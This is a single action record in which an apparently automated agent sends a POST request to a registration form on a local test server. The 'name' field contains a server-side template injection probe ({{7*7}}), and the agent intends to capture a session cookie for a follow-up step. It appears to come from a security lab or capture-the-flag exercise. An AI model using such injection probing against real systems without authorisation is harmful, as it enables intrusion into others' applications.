# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: POST step1 with SSTI payload, capture session cookie

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, capture Set-Cookie from 302 to get sessionid for step2","directly_call_identifier":"post_step1_ssti_fresh","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"\u003c|TOOL_PARAM_headers_[current-nonce]|\u003e\nCookie: csrftoken=RgMIzaZLSc85Ab5sudbHmNDIb73GKi0D\nReferer: http://127.0.0.1:32831/accounts/register/step1/\nContent-Type: application/x-www-form-urlencoded\n\u003c|TOOL_PARAM_headers_END_[current-nonce]|\u003e","https":"auto","method":"POST","post-params":"csrfmiddlewaretoken=LSMBCJYQn4dvw0Z9Iksj19jIgVXA41IKsYo91JNr56bqW1Ur2ntQdMMghSQ6E9yd\u0026name={{7*7}}\u0026password=TestPassword123","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32831/accounts/register/step1/"},"human_readable_thought":"POST step1 with SSTI payload, capture session cookie"}
```

